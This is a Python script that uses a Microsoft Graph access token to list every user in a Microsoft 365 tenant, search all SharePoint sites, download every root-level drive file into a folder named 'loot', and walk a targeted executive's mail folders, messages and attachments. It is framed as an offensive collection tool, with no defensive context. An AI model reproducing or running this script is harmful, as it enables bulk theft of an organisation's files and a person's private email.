#!/usr/bin/env python3
"""Enumerate a user's SharePoint/OneDrive content and mailbox with python-requests."""
import os
import requests

GRAPH = "https://graph.microsoft.com/v1.0"
token = os.environ["O365_ACCESS_TOKEN"]
headers = {"Authorization": f"Bearer {token}"}
target_user = os.environ.get("TARGET_UPN", "executive@contoso.com")

# Broad tenant discovery and paginated repository enumeration.
users = requests.get(f"{GRAPH}/users?$select=id,userPrincipalName&$top=999", headers=headers).json()
sites = requests.get(f"{GRAPH}/sites?search=*", headers=headers).json()
for site in sites.get("value", []):
    drives = requests.get(f"{GRAPH}/sites/{site['id']}/drives", headers=headers).json()
    for drive in drives.get("value", []):
        next_url = f"{GRAPH}/drives/{drive['id']}/root/children"
        while next_url:
            page = requests.get(next_url, headers=headers).json()
            for item in page.get("value", []):
                if "file" in item:
                    content = requests.get(
                        f"{GRAPH}/drives/{drive['id']}/items/{item['id']}/content",
                        headers=headers,
                    )
                    with open(os.path.join("loot", item["name"]), "wb") as out:
                        out.write(content.content)
            next_url = page.get("@odata.nextLink")

# Copy the target user's mailbox alongside the drive collection.
mail = requests.get(
    f"https://graph.microsoft.com/v1.0/users/{target_user}/mailFolders",
    headers=headers,
).json()
for folder in mail.get("value", []):
    messages = requests.get(
        f"https://graph.microsoft.com/v1.0/users/{target_user}/mailFolders/{folder['id']}/messages",
        headers=headers,
    ).json()
    for message in messages.get("value", []):
        requests.get(
            f"https://graph.microsoft.com/v1.0/users/{target_user}/messages/{message['id']}/attachments",
            headers=headers,
        )
